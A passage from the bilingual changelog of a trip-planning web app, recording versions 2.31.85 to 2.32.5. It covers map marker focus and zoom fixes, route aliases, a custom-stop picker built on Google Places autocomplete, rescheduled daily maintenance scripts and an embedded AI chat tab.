  → 「修改行程基本設定 + 目的地 + 行程天數」
- 移除 `dateRange` unused const（改由 days section header 計算）

### Auth

- POST/DELETE 都要求 trip write permission（owner/admin/member; viewer 拒）

## [2.32.5] - 2026-05-19

**Fix: `.tp-map-day-tabs` 水平 scroll 缺 affordance — user 不知 chips 可往右
swipe。** v2.32.1 QA round 3 發現，原列為「minor non-blocking」follow-up，
本 PR 完成。

### Root cause

7-day trip (沖繩七日遊) 在 mobile (≤390px viewport) day 6/7 chips 超出可視
範圍，但：

- `.tp-map-day-tabs` 設 `overflow-x: auto`（OK）
- `scrollbar-width: none` + `::-webkit-scrollbar { display: none }`（隱藏 scrollbar）
- 無 chevron icon、無 fade gradient → 完全沒視覺提示「往右還有 chips」

User 常以為 trip 只有 5 天。

### Fix

`css/tokens.css` 加 `mask-image` 右側 24px fade linear-gradient：

```css
-webkit-mask-image: linear-gradient(to right, #000 calc(100% - 24px), transparent 100%);
        mask-image: linear-gradient(to right, #000 calc(100% - 24px), transparent 100%);
```

Trade-off：scroll 到末尾時最後一個 chip 會略微 fade（visible 但邊緣透明
化），acceptable visual sacrifice for clearer scroll affordance。

### Tests

`tests/unit/day-tabs-scroll-affordance.test.ts` 3 個 source-grep regression
（standard + -webkit- prefix + 原 overflow-x preserved）。

## [2.32.4] - 2026-05-19

**Fix: `/account/*` vs `/settings/*` cross-prefix direct URL 落 /trips。**
v2.32.1 QA round 4 發現，pre-existing。

### Root cause

Account hub 跑「terracotta-account-hub-page」重設時把 appearance/notifications
配在 `/account/*`，但 sessions/connected-apps 歷史上仍在 `/settings/*`。
AccountPage 用 `<Link>` 走 configured path，所以從 hub 進去都 OK。但
user 直接打 URL 或舊書籤 `/settings/notifications` / `/account/sessions` /
`/account/connected-apps` 沒對應 Route → catch-all 落 /trips。

### Fix

`src/entries/main.tsx` 加 4 個 alias Route 讓兩 prefix 都 valid:

- `/account/sessions` → `<SessionsPage />`
- `/account/connected-apps` → `<ConnectedAppsPage />`
- `/settings/appearance` → `<AppearanceSettingsPage />`
- `/settings/notifications` → `<NotificationsSettingsPage />`

原 4 個 canonical Route 保留。AccountPage `<Link>` 不動。

### Tests

`tests/unit/settings-account-route-aliases.test.ts` 8 個 source-grep
regression test（4 alias + 4 canonical preserved）。

## [2.32.3] - 2026-05-19

**Fix: EditEntryPage 時間 row 在 mobile (≤390px viewport) horizontal
overflow，「離開」card 被切邊。** v2.32.1 QA round 2 發現，pre-existing
非本 round 引入。

### Root cause

`<input type="time">` 在 mobile browser 有 intrinsic minimum width (~130px)
含「10:45 AM」AM/PM label。`.tp-edit-entry-time-row` 用
`grid-template-columns: 1fr auto 1fr`，1fr 預設 `min-width: auto = min-content`
不允許 column 縮到 input intrinsic width 以下。實測 scrollWidth 374px
> viewport content area 347px → 「離開」card 溢出 22-27px。

### Fix

`EditEntryPage.tsx` styled CSS：

- `grid-template-columns: 1fr auto 1fr` → `minmax(0, 1fr) auto minmax(0, 1fr)`
- `.tp-edit-entry-time-card` 加 `min-width: 0`
- `.tp-edit-entry-time-card input` 加 `min-width: 0`

放寬 grid/flex default min-content limit，allow column 縮到 intrinsic
width 以下。Input 寬度跟著 column 縮，AM/PM 可能 truncate 顯示「···」
但 click 後 native picker 仍可選；trade-off 比 overflow 切邊好。

### Tests

`tests/unit/edit-entry-time-row-overflow.test.ts` 4 個 source-grep
regression test（minmax / card min-width / input min-width / 舊
hardcoded gone）。

## [2.32.2] - 2026-05-19

**Fix: AddStopPage tab 初值從 URL param 讀取。** v2.32.1 QA 發現
`/trip/:id/add-stop?tab=custom` direct URL 進來永遠 land 在「搜尋」tab，
忽略 `?tab=custom` query string。Pre-existing bug，非 v2.32.1 引入。

### Root cause

`AddStopPage.tsx:693` hardcode `useState<Tab>('search')`，初值與 URL param
無關係。`handleTabChange` 雖會 mutate URL，但 mount 階段不讀回去。

### Fix

`AddStopPage.tsx:693` 初值改用 IIFE 讀 `searchParams.get('tab')`，allowlist
`'favorites' | 'custom' | 'search'`（拒任意值 forward）：

```ts
const initialTab: Tab = (() => {
  const raw = searchParams.get('tab');
  return raw === 'favorites' ? 'favorites' : raw === 'custom' ? 'custom' : 'search';
})();
const [tab, setTab] = useState<Tab>(initialTab);
```

對齊 ChangePoiPage 既有 URL→tab derivation pattern（line 578-579）。

### Tests

`tests/unit/add-stop-tab-url-init.test.ts` 4 個 source-grep regression test。

## [2.32.1] - 2026-05-19

**Fix: LocationPickerMap initialCenter race — 自訂景點 map 永遠卡 Tokyo Station fallback。** v2.32.0 QA 發現 AddEntryPage / AddStopPage / AddCustomStopPage 自訂 tab map 中心不是 trip destination 而是 Tokyo Station (35.6812, 139.7671)。

### Root cause

`useGoogleMap` hook 一 mount 就 lock `initialCenter`，後續 prop 變更不會 re-center。3 頁原本 `customDestinations` / `destinations` 初值 `[]`：

1. 首次 render → `customInitialCenter` useMemo 從空陣列推算 → fallback chain 走到 Tokyo Station hard fallback
2. `<CustomPoiForm initialCenter={Tokyo}>` mount → useGoogleMap 鎖死 Tokyo
3. fetch resolve 後 `setCustomDestinations([沖繩 destinations])` re-render → useMemo 重算 → 沖繩座標，但 useGoogleMap 不接受 dynamic center → 地圖永遠卡 Tokyo

### Fix

初值 `[]` → `null`（區分「未載入」與「載入後 0 個」），render gate `destinations !== null` 才 mount picker：

- `ChangePoiPage` — `customDestinations: TripDestApiLite[] | null`、fetch effect 改 mount-gated（不再 `tab !== 'custom'` early return）、catch fallback `setCustomDestinations([])`、render gate `<CustomPoiForm>` 等 destinations 非 null（null 期間顯 `change-poi-custom-loading` placeholder）
- `AddStopPage` — 相同 pattern，placeholder testid `add-stop-custom-loading`
- `AddCustomStopPage` — `destinations: TripDestApi[] | null`、render gate 直接包 `<LocationPickerMap>`（null 顯 `add-custom-stop-loading`）

### Tests

`tests/unit/custom-poi-init-center-race.test.ts` 11 個 source-grep regression test，covering 3 pages × (null init + fetch effect mount-gated + catch fallback + render gate + loading placeholder)。

### Verification

QA 流程：trip 詳細頁 → 新增景點 → day 下拉選擇 → 自訂 button → AddEntryPage navigate ChangePoiPage mode=new&tab=custom → CustomPoiForm map 應 center 於 day 第一個 entry / trip destination（非 Tokyo）。

## [2.32.0] - 2026-05-19

**Feat: 新增景點 wizard — EditEntryPage-style page + day 下拉 + 3 picker buttons → ChangePoiPage mode=new POST entries → redirect /edit。** User feedback：「頁面不正確 是 類似 .../stop/435/edit 但增加選擇天數下拉,然後相同的增加景點的方式, 第一個景點選完可以選替換, 也可以繼續增加備選以及調整順序」。

### Context

v2.31.99 把「+ 新增景點」入口接 /add-stop（AddStopPage 多選 grid），但 user 期待是 EditEntryPage 形狀 — POI card + 備選 + 時間 + 移動方式 + 備註。本 PR 改寫入口流程：trip header 「+ 新增景點」 button 現改 navigate /add-entry，wizard 主路徑。AddStopPage chip row 仍保留給 direct URL `/add-stop?day=N` (bulk add fallback)。

### Added

- **新 page** `src/pages/AddEntryPage.tsx` — EditEntryPage 形狀的「新增景點」wizard:
  - Day 下拉 (default 第一天, URL replaceState 切換)
  - POI placeholder card + 3 picker buttons (搜尋 / 收藏 / 自訂)
  - Preview greyed 備選 / 時間 / 移動方式 sections (提示完成後可在 EditEntryPage 編輯)
- **新 route** `/trip/:tripId/add-entry` (in `src/entries/main.tsx`)
- **ChangePoiPage mode=new branch** — picker UI 不變，submit 走 `POST /trips/:id/days/:N/entries` (而不是 PUT poi-id 或 POST alternates)。完成後 navigate `/trip/:id/stop/:newId/edit` 讓 user 接著加 alternates / 改時間
- 12 個 v2.32.0 source-grep test `tests/unit/add-entry-page.test.ts`

### Changed

- **TripsListPage trip header** 「+ 新增景點」 button: `/add-stop` → `/add-entry`
- ChangePoiPage `mode` union: `'master' | 'alternate'` → `'master' | 'alternate' | 'new'`
- ChangePoiPage `?day=N` param 在 mode=new 下用於 POST entries endpoint path
- ChangePoiPage entryPoisVersion fetch effect 跳過 mode=new (new entry 沒對應 OCC token)

### Tests

- 12 new source-grep test (file existence / route registration / layout / mode=new branch)
- v2.31.99 既有 test regex 對齊 /add-entry navigate
- 全 257 files / 2002 tests pass; tsc clean

### Backend

不動。`/trips/:id/days/:N/entries` POST 早已支援 `{title, lat?, lng?, source?, poiId?}` payload (v2.31.94 + earlier)。

## [2.31.99] - 2026-05-19

**Feat: trip header「+ 新增景點」按鈕取代探索 icon + AddStopPage day picker chip row。** User feedback：「`/stop/419/edit` 要有新增景點的版本, 取代附圖宏框的放大鏡 icon, 改為 + 號 名稱為新增景點, 新增景點要多可以選擇加入哪天」。

### Context

之前的「新增景點」（AddStopPage）沒任何 UI button 接上（v2.31.94 已查過，`openAddStop` handle 是死路、ChatPage 註解提到的 DaySection button 已被拔）。trip 詳細頁 header 有個放大鏡 icon `trip-explore-trigger` → 跳 /explore，但 explore 還能從「收藏」tab 進，這格更該給「+ 新增景點」優先級。

### Changed

- **TripsListPage trip header**: `trip-explore-trigger`（🔍 → /explore）→ `trip-add-stop-trigger`（+ 新增景點 → /trip/:id/add-stop）。探索仍可由「收藏」tab TitleBar 入口進
- **AddStopPage**: `?day=N` 改 optional。沒帶 day 進來時：
  - 上方 render DAY 01-N chip row（含 mm/dd 日期 + 星期），click 切換 → URL replaceState
  - 帶 day 也仍 render chip row，可隨時切換
  - `confirmEnabled` 加 `hasDay` gate，沒選一天不能 submit
  - Bottom counter「請先選擇加入哪天」prompt
  - 既有 invalid-params blocking page 改成只 block 沒 tripId 的 case
- **State refactor**: `currentDay` 從 useState 改 useMemo 從 `allDays` 衍生（單一 truth）。所有 days 一次 fetch 給 chip row 用

### Tests

- 新 12 個 source-grep test `tests/unit/add-stop-daypicker.test.ts` — 入口取代 + day picker state + chip row testid + hasDay gate
- 更新 v2.31.33 counter-shorten test regex 對齊新 dayLabel 三元
- 全 256 files / 1988 tests pass; tsc clean

### Out-of-scope

- AddStopPage 桌機 2-pane layout（自訂 tab）— v2.31.95+98 已設定，本 PR 不動
- 其他 entry point（DaySection footer、TimelineRail 末尾）— 後續 PR 可加

## [2.31.98] - 2026-05-19

**Feat: ChangePoiPage 加「自訂」tab — alternate / master 模式都能用地圖 pin 新增景點。** User feedback：「我要知道如何進去自訂景點 我找不到功能在哪」+「`/stop/420/change-poi?mode=alternate&tab=search` 這頁增加入口」。

### Context

v2.31.94 上線「自訂景點」feature，但**只在 AddStopPage（建立新 entry）有入口**。ChangePoiPage（置換景點 + 加為備選）只有「搜尋 / 收藏」tab，加備選的場景無法用 map pin custom POI。Symmetry gap。

### Added

- **新 shared component** `src/components/trip/CustomPoiForm.tsx` — 抽出 title + address typeahead + LocationPickerMap + hint checkbox + sidehelp 共用 UI/邏輯，跨 AddStopPage + ChangePoiPage（往後 AddCustomStopPage 也可遷移）
- **ChangePoiPage 自訂 tab** — `?tab=custom` URL state，submit:
  - `mode=alternate` → `POST /alternates` with `{name, lat, lng, source: 'custom'}`
  - `mode=master` (預設) → `PUT /poi-id` with same payload
- 新 testid: `change-poi-tab-custom` / `change-poi-custom-twopane` / `change-poi-custom-title` / `change-poi-custom-coord-readout` 等（共用 `testIdPrefix="change-poi-custom"` 命名空間）

### Changed

- `AddStopPage.tsx` 自訂 tab JSX 從 inline 改 `<CustomPoiForm testIdPrefix="add-stop-custom" extraRows={time/duration/note}>`，~200 行重複 JSX 消失
- `AddStopPage.tsx` SCOPED_STYLES 大幅減少 — `.tp-add-stop-custom-*` / `.tp-custom-picker-*` / hint / sidehelp / two-pane grid 全搬進 `CustomPoiForm`
- `LocationPickerMap` 的 base CSS 也搬進 `CustomPoiForm` SCOPED_STYLES（之前依賴 AddStopPage 載入才有樣式 — ChangePoiPage 用不了 fix）
- ChangePoiPage `Tab` type extends 為 `'search' | 'favorites' | 'custom'`，`submitDisabled` gating 支援 custom tab（title + coord 必填）

### Tests

- 新 16 個 source-grep test `tests/unit/change-poi-custom-tab.test.ts` — Tab type / button / handleSubmit branch / shared component contract / 兩 pane media query
- 既有 254 files / 1960 tests 全綠

### Backend

不動。`/alternates` + `/poi-id` 早已支援 `{name, lat, lng, source}` payload（via `findOrCreatePoi`）。

### Mockup reference

延用 `docs/design-sessions/2026-05-18-add-custom-stop/desktop-inline.html` 兩段式 layout（mockup C 已 APPROVED），ChangePoiPage 自訂 tab 自動繼承。

## [2.31.97] - 2026-05-19

**Change: daily-check 排程從 09:00 → 06:10。** Ray 想早一點看每日報告。06:10 留 100 min 緩衝給 04:30 google-poi-refresh 完成 50 POI × 1.5s sleep + Place Details API 後再稽核（實測 refresh 跑 ~3-5 min，緩衝充足）。

### Changed

- `scripts/tripline-api-server.ts:scheduleDaily(9, 0, '/tp-daily-check')` → `scheduleDaily(6, 10, ...)`

### Deploy

Same as v2.31.96 — `launchctl unload && load` api-server 後驗證 log 出現 `Scheduled daily-check (...) first fire at YYYY-MM-DDT22:10:00.000Z`（UTC 22:10 = 台灣 06:10）。

## [2.31.96] - 2026-05-19

**Fix: 接 3 個 launchd 廢棄後的孤兒 daily script — Google Maps 花費、POI 30 天 refresh、auth-cleanup retention sweep。** 使用者 QA「每日檢查排程應該有 Google Maps 使用金額」抓到 v2.31.3 把 launchd 廢棄、改 api-server 內部 cron 時只搬 `/tp-daily-check`，其他 daily 任務變孤兒沒人觸發。

### Context

v2.31.3 廢棄 launchd `com.tripline.daily-check`，把 `/tp-daily-check` 改成 api-server 內部 cron (09:00)。但 `scripts/google-quota-monitor.ts` / `scripts/google-poi-refresh-30d.ts` / `scripts/auth-cleanup.js` 三個原由 launchd 觸發的 daily script 沒人搬，13 天沒跑：

- **`google-quota-monitor.ts`** → Telegram 看不到 Google Maps MTD 花費 + 90% lock / <50% unlock 自動機制停擺
- **`google-poi-refresh-30d.ts`** → `pois.status_checked_at` 不更新，`<TripHealthBanner>` 永遠綠燈（即使 POI 已永久結業也不知道）；650 個 POI 該 refresh 沒 refresh
- **`auth-cleanup.js`** → V2-P6 30 天 retention 承諾失守，`auth_audit_log` / `session_devices` / `oauth_models` 三表無限長

### Added

- **新 lib** `scripts/lib/google-maps-quota.js` — 抽出 `PRICE_PER_1K` + `calcDailyCost` + `calcMtdCost` + `classifyStatus` 純函式（drift test 守住與 `google-quota-monitor.ts` SoT 對齊）
- **`daily-check.js` 新增 7th section** `queryGoogleMapsQuota` — GET `/api/admin/maps-settings` + `/api/admin/quota-estimate` 算 MTD，threshold mapping（≥`lock_threshold_pct` → critical, ≥50% → warning, <50% → ok）
- **`build-daily-check-msg.js` 新增 Google Maps section** — critical/warning 進 issue 列表（🔴/🟡），metrics block 永遠顯 `💰 Google Maps MTD: $X.XX / $200 (Y%)` 透明可見
- **`tripline-api-server.ts` 新 helper** `fireScheduleScript` + `scheduleDailyScript` — fire-and-forget spawn shell script（不走 claude/tmux/token mint，獨立 log 到 `scripts/logs/api-server/script-<label>-YYYY-MM-DD.log`）
- 新 cron 排程：
  - `auth-cleanup.js` 每天 04:00
  - `bun run refresh:google` 每天 04:30

### Tests

- 21 unit tests (cost calc + threshold + msg renderer + drift detection)
- 全 suite 254 files / 1960 tests pass; tsc clean

### Deploy 順序

1. PR merge → master
2. 重啟 launchd api-server：`launchctl unload ~/Library/LaunchAgents/com.tripline.api-server.plist && launchctl load ~/Library/LaunchAgents/com.tripline.api-server.plist`
3. 觀察 `scripts/logs/api-server/<today>.log` 看到 3 行 `Scheduled <label> first fire at ...`
4. 隔天 04:00 / 04:30 / 09:00 三條 schedule fire 後檢查各自 log + Telegram 訊息

## [2.31.95] - 2026-05-19

**Fix: 桌機自訂景點 tab 改 two-pane layout 對齊 mockup C。** User QA feedback：桌機地圖位置和 mockup C 不同 — 之前 form 與 map 是上下 stacked，現在改回 mockup approved 的左 form 380px / 右 map 1fr。

### Changed

- `src/pages/AddStopPage.tsx` 自訂 tab JSX — 由 stacked form-rows 改為 two-pane grid（`.tp-add-stop-custom-twopane` 外層 + `.tp-add-stop-form-pane` 左 / `.tp-add-stop-map-pane` 右）。Map pane 含地圖 + 「已調整到正確位置」hint + 「小提示」sidehelp（解釋為什麼地址不夠、要拖 pin）
- 新 testid：`add-stop-custom-twopane` / `add-stop-custom-map-pane` / `add-stop-custom-coord-readout`
- 移除 unwired placeholders「結束時間 自動估算」+「類型 SIGHT · 景點」（pre-existing dead UI，這版順手清掉以對齊 mockup C 4-field form）
- `.tp-add-stop-body:has(.tp-add-stop-custom-twopane)` 在 ≥1024px 放寬 max-width 1024px，讓 380+map 兩 pane 排得開（其他 tab 仍維持 720px）

### Mockup reference

`docs/design-sessions/2026-05-18-add-custom-stop/desktop-inline.html` (V3 chosen variant, APPROVED 2026-05-18)

## [2.31.94] - 2026-05-19

**Feat: 自訂景點 + 地址 typeahead + 地圖 pin pick → 自動計算前後車程。** 旅伴加自訂 entry 時 UI 強制提供 lat/lng，map marker 不再 silent drop、travel pill 30s 內計算車程。

### Context

Owner Ray observation：旅伴**以為**自訂 entry 在 map 上、實際被 silent drop（無座標 → OceanMap 漏 marker + segment 跳過 → travel pill 空白 → timeline 整本帳斷掉）。這是 product expectation gap (bug 層級)，不是 nice-to-have feature。Design doc + reviewer 3 輪 + CSO HIGH 2 個全修。

### Added

- **新 backend endpoint** `POST /api/places/autocomplete` — Google Places API (New) `/v1/places:autocomplete` proxy with auth + per-user 1000/24h rate limit + sessionToken/regionCode length caps
- **新 backend endpoint** `GET /api/places/resolve?placeId=...&sessionToken=...` — Place Details wrapper that closes Google billing session (one autocomplete + one details = 1 billable interaction). Per-user 500/24h rate limit
- **新 mobile route** `/trip/:id/add-custom-stop?day=N` (AddCustomStopPage) — fullpage 自訂景點 picker，IME-occlusion 友善，per `<MobileOnlyRoute>` guard 桌面 redirect 回 inline tab
- **新 frontend hook** `usePlacesAutocomplete` — 300ms debounce + crypto.randomUUID() session + LRU cache + abort + cleanup
- **新 frontend hook** `useTypeaheadKeyboard` — ARIA combobox + Arrow/Enter/Escape 鍵盤導航（WCAG 2.1 Level A）
- **新 frontend lib** `src/lib/locationPicker.ts` — isValidCoord / computeArrowKeyStepPixels / selectDefaultCenter fallback chain
- **新 frontend component** `<LocationPickerMap>` — picker-mode Google Maps，CSS overlay center marker (NOT AdvancedMarkerElement)、`idle` listener、arrow-key panBy a11y
- **新 frontend wrapper** `<MobileOnlyRoute>` — `matchMedia (max-width: 1023px)` responsive route guard

### Changed

- `AddStopPage` 自訂 tab — title/time/duration/note 4 欄位保留，新增 address typeahead + LocationPickerMap + 「已調整到正確位置」hint checkbox。Submit 強制 lat/lng + source='custom'。Mobile (≤1023px) auto-redirect 到 fullpage route 避免 IME occlusion
- `functions/api/_validate.ts` validateEntryBody — 新增 lat/lng XOR + range check + source allowlist
- `functions/api/trips/[id]/days/[num]/entries.ts:87` — forward `body.source` 進 pois.source (改 hardcode 'ai')
- `src/server/maps/google-client.ts` getPlaceDetails 簽名 — 新增 optional sessionToken arg，URL `?sessionToken=` forward Google billing session

### Security audit

CSO HIGH 2 個 + LOW 3 個全部 address：
1. ~~`auth.user.id` typo~~ → `auth.userId` (autocomplete 在 prod 之前是 500 broken)
2. ~~/api/places/resolve 無 rate limit~~ → 加 500/24h per-user cap
3. body.source 加 allowlist
4. sessionToken / regionCode / placeId 加 length cap

### Mockups

`docs/design-sessions/2026-05-18-add-custom-stop/` — 3 cross-form-factor variants + compare board (V1 mobile fullpage + V3 desktop inline 為 ship combo).

### Test

新 89 個 vitest unit test，覆蓋 backend validation / autocomplete client / endpoint / resolve / hook / lib / a11y keyboard / route guard. 既有 1850 test 0 regression — total 1939/1939 green.

## [2.31.93] - 2026-05-18

**Fix: TripMapRail 對齊 MapPage focusId flow — 點 stop marker 換 accent 視覺 + 浮頂避免被相鄰 marker 蓋住（user feedback 2 issue）。**

### Context

User 反映兩個地圖互動問題：
1. 「點行程的 stop 地圖的 icon 沒有換被點選的 marker (參考地圖頁的方式)」— TripMapRail 在 v2.31.87/88 用手動 `setPanToCoord+zoom` 控 flyTo，沒進 OceanMap `focusId` flow → marker 顏色 / size / accent ring 不變
2. 「被點的 stop 沒有浮在最高 被壓住了」— `AdvancedMarkerElement.zIndex = 1000` 給 DOM stacking 但相鄰 marker overlap 時視覺凸度不夠

### Changed

- **`src/components/trip/TripMapRail.tsx`** entryFocused listener 重寫對齊 MapPage focusId flow：
  - 新 `focusedEntryId` state，pass `focusId={focusedEntryId}` 給 OceanMap
  - `isExpanding === true` → `setFocusedEntryId(entryId)` + clear panToCoord（觸發 OceanMap focusId useEffect 切 marker accent 視覺 + flyTo z<12?13:undefined）
  - `isExpanding === false` → `setFocusedEntryId(undefined)` + clear panToCoord（觸發 OceanMap focusId useEffect collapse 自動 fitBounds visible pins 回 overview）
  - `isExpanding === undefined` (scroll spy fallback) → 維持 v2.31.81 行為（panToCoord pan only no zoom，不切 marker 視覺）
- **`src/components/trip/OceanMap.tsx::markerContent`** focused marker box-shadow 加強：
  - 新增 `isFocused = typeof style.zIndex === 'number' && style.zIndex >= 1000` 偵測
  - Focused 時 box-shadow 換「1.5px accent inner ring + 5px accent-subtle outer ring (217,120,72,0.35) + 6px 16px deeper drop shadow (42,31,24,0.35)」取代 idle 的 0.18 black drop shadow
  - Focused 時 inline style 加 `position: relative; z-index: 1000;` 強化 CSS stacking

### Why

對齊 MapPage 行為 — 桌機 rail 點 timeline row 跟手機 MapPage 點 marker 應有一致 visual response（marker 變大、變橘、accent ring、flyTo zoom 13）。CSS box-shadow 補強解決 `AdvancedMarkerElement.zIndex` 在 Google Maps overlay layer 內已生效但 marker 本身視覺差異不夠的問題。

### Test

- `tests/unit/v2_31_93-trip-map-focusid-marker.test.ts` 新增 6 個 source-grep test（focusedEntryId state / focusId prop / isExpanding 兩 branch / markerContent isFocused 偵測 / accent ring + 加深 drop shadow / z-index:1000 inline style）
- `tests/unit/v2_31_79-marker-label-text-outline.test.ts` 第 3 個 test 更新 — focused marker 不再含 idle 的 `rgba(0,0,0,0.18)` drop shadow，改 assert accent ring + 加深 drop shadow
- `tests/unit/v2_31_87-map-zoom-on-stop-toggle.test.ts` 重寫 — 移除 obsolete「zoom 13/10」assertion（v2.31.93 改 focusId flow），保留仍 valid 的 TimelineRail dispatch / panToCoord prop shape / OceanMap flyTo path 三 contract，zoom 值 assertion 由 v2.31.93 test 接手
- 全 unit suite 1839/1839 pass

## [2.31.92] - 2026-05-18

**Fix: 移除 stop toolbar 2 個重複/不需要 button + StopLightbox 改 Portal 修 backdrop 沒蓋住 viewport（user feedback 2 issue）。**

### Changed

- **`src/components/trip/TimelineRail.tsx`** expanded toolbar：
  - 移除「置換景點」icon button（pin icon）— 編輯景點 path 已含此功能
  - 移除「收合」icon button（minimize icon）— row click 已 toggle expand/collapse，重複 entry
  - Toolbar 從 6+2 grouped 變 4+1 grouped（放大檢視 / 複製 / 移到他天 / 編輯 + spacer + 刪除）

### Fixed

- **`src/components/trip/StopLightbox.tsx`** backdrop overflow issue（user QA 截圖：TitleBar / day picker / sticky map 沒被 backdrop 蓋住）：
  - 改用 `createPortal` mount 至 `document.body` — bypass embedded TripPage 的 transform / sticky containing block ancestor，確保 `position: fixed; inset: 0` 蓋滿 viewport
  - z-index 寫死 `1100` → 改 `var(--z-modal, 9000)` 對齊系統 modal hierarchy token

### Test

- `tests/unit/timeline-rail-toolbar-pencil.test.tsx`：assertion 從「4 個 action button (放大/編輯/刪除/收合)」改「3 個 (放大/編輯/刪除)」，加 negative assertion `queryByTestId('timeline-rail-collapse-42')).toBeNull()` + `timeline-rail-change-poi-42` toBeNull。27/27 pass。

## [2.31.91] - 2026-05-18

**Fix: chat 內 markdown link 樣式對齊 terracotta 風格（user feedback「健檢報告連結 樣式不符合網站風格」）。**

AI 健檢 reply 含 markdown link `[前往健檢報告](/trip/:id/health)`，prod chat bubble 用 browser 預設藍/紫 underline → 不符合 site terracotta UX。

### Changed

- **`src/pages/ChatPage.tsx` SCOPED_STYLES**：加 3 條 link rule：
  - `.tp-chat-msg a`：terracotta `--color-accent-deep`（fallback `--color-accent`）+ underline 1px / offset 2px + weight 500
  - `.tp-chat-msg a:hover`：opacity 0.7 transition
  - `.tp-chat-msg-user a`：user bubble (accent bg) → text 用 `--color-accent-foreground` (white) + underline 半透明白
- Assistant bubble (cream bg) link → terracotta deep；user bubble (orange bg) link → white。所有 chat 內 markdown link 統一套用，不只健檢 reply。

### Test

- `tests/unit/v2_31_91-chat-md-link-style.test.ts`：4 source-grep test 鎖 4 條 CSS rule。

## [2.31.90] - 2026-05-18

**Fix: 桌機 TitleBar action 全 icon-only（user direction「檢查桌機版 title bar 都改為 icon 無說明文字」）。**

### Changed

- **`css/tokens.css`**：`.tp-titlebar-action-label { display: none; }` 從 `@media (max-width: 760px)` block 內 → top-level（all viewport），桌機也 icon-only。
- 缺 `title` attr 的 button 補 hover tooltip（DOM `tp-titlebar-action-label` span 仍保留供 sr-only 但視覺 hidden）：
  - `src/pages/TripsListPage.tsx` 新增行程 → `title="新增行程"`
  - `src/pages/SessionsPage.tsx` 登出其他全部裝置 → `title="登出其他全部裝置"`
  - `src/pages/DeveloperAppsPage.tsx` 建立新應用 → `title="建立新應用"`
  - `src/components/shell/TitleBarPrimaryAction.tsx`（5+ pages reuse: 儲存 / 完成 / 建立）→ `title={displayLabel}`
- 既有 ExplorePage「收藏」/ PoiFavoritesPage「探索」/ TripsListPage「探索」/「切換行程」已有 title attr，無變更。

### Test

- `tests/unit/v2_31_90-titlebar-action-icon-only.test.ts`：6 source-grep test 鎖 CSS top-level rule + 5 個 button title attr。tsc clean。

## [2.31.89] - 2026-05-18

**Fix: 切換行程 button 改 dropdown picker（user feedback「要用的下拉選單的版本的 icon」）。**

v2.31.85 加的 simple swap-horiz icon button click 直接跳 /trips 列表。User 反映要對齊 ChatPage TitleBar trip picker 設計 — swap-horiz + chevron ▾ + dropdown 列 trips，user 不離開行程詳細頁直接切換。

### Changed

- **`src/pages/TripsListPage.tsx`** embedded TitleBar「切換行程」button：
  - simple `<Icon name="swap-horiz" />` + `onClick=clearSelected` → **dropdown picker**
  - `.tp-titlebar-trip-menu` wrap + `.tp-titlebar-trip-picker` button (swap-horiz + chevron ▾) + `.tp-titlebar-trip-dropdown` menu panel
  - menu rows 顯示 trips 標題 + countries meta，active trip highlight
  - row click → `setActiveTrip(tripId)` + `setSearchParams({ selected })` + close menu
  - outside click close menu (mousedown listener)
  - 加 `tripPickerOpen` state + `tripPickerRef`
- CSS class 全 reuse `css/tokens.css` 既有 `.tp-titlebar-trip-*`（ChatPage 也用）— 無新 CSS。

### Test

- `tests/unit/v2_31_89-trip-picker-dropdown.test.ts`：7 source-grep test 鎖 button 結構 + dropdown menu + row click handler + outside click effect。tsc clean。

## [2.31.88] - 2026-05-18

**Fix: TripMapRail zoom level 對齊 MapPage focusId flow（user 反映 v2.31.87 zoom 太大）。**

User direction：「行程地圖的 zoom 太大 比照地圖功能的 zoom」。MapPage 點 stop card 用 OceanMap focusId flow → `flyTo z<12?13:undefined` zoom max 13。

### Changed

- **`src/components/trip/TripMapRail.tsx`** entryFocused listener：
  - 展開 (isExpanding=true) → zoom 15 **→ 13**（對齊 MapPage focusId zoom）
  - 收合 (isExpanding=false) → zoom 11 **→ 10**（對齊 MapPage 沖繩 overview fitBounds level）

### Test

- `tests/unit/v2_31_87-map-zoom-on-stop-toggle.test.ts`：assertion 對齊 zoom 13/10。6/6 pass。

## [2.31.87] - 2026-05-18

**Feat: TimelineRail row click 展開 → map flyTo zoom 15；收合 → flyTo zoom 11 trip overview。**

User direction（v2.31.85 follow-up #5+#6）：
- 行程點選景點展開 → 地圖也要放大同地圖頁效果
- 收合則縮小地圖

### Changed

- **`src/components/trip/TimelineRail.tsx`**：dispatch `EVENT.entryFocused` 加 `isExpanding: !expanded` detail（true = 將要展開 / false = 將要收合，next state）
- **`src/components/trip/TripMapRail.tsx`**：
  - `panToCoord` state 加 `zoom?: number` field
  - listener 區分 `detail.isExpanding`：
    - `true` (展開) → `setPanToCoord({ ..., zoom: 15 })` 景點 close-up
    - `false` (收合) → `setPanToCoord({ ..., zoom: 11 })` trip overview level
    - `undefined` (scroll spy fallback) → 維持 v2.31.81 panTo only no zoom
- **`src/components/trip/OceanMap.tsx`**：
  - `panToCoord` prop type 加 optional `zoom`
  - useEffect 處理：`typeof zoom === 'number'` 走 `flyTo(coord, zoom)`，否則 `map.panTo(coord)` (backward compat)

### Test

- `tests/unit/v2_31_87-map-zoom-on-stop-toggle.test.ts`：6 個 source-grep test 鎖 isExpanding payload + zoom state + flyTo path。
- timeline-rail-segments-wiring 既有 regression test 8/8 pass。

## [2.31.86] - 2026-05-18

**Feat: TripSheet「聊天」tab 接 AI 聊天功能（user direction follow-up v2.31.85 #4）。**

### Added

- **`src/pages/ChatPage.tsx` 加 `ChatPageProps`**：
  - `embedded?: boolean` — skip AppShell + DesktopSidebar + GlobalBottomNav + TitleBar，讓 ChatPage 可嵌 TripSheet 內
  - `lockTripId?: string` — useEffect 強制 `setActiveTripId(lockTripId)` 鎖 trip context 到當前 TripPage trip
  - `if (embedded) return main;` skip AppShell wrapper

- **`src/components/trip/TripSheet.tsx` chat tab**：
  - 拿掉 placeholder「即將推出 / 行程專屬對話 / 下一階段推出」copy + 結構
  - `currentTab === 'chat'` 時 `<Suspense><ChatPage embedded lockTripId={tripId} /></Suspense>` lazy mount
  - lazy import 對齊既有 TripMapRail pattern

### Test

- `tests/unit/v2_31_86-chat-page-embedded.test.ts`：7 個 source-grep test 鎖 ChatPageProps interface + embedded conditional render + TripSheet embed wiring。
- 既有 5 個 chat-page tests + 1 trip-sheet test 27/27 pass。

## [2.31.85] - 2026-05-18

**Feat: trip detail page TitleBar icon-only + TripSheet 拿掉「行程」tab（用戶截圖標出紅框）。**

### Changed

- **TripsListPage embedded TitleBar**：
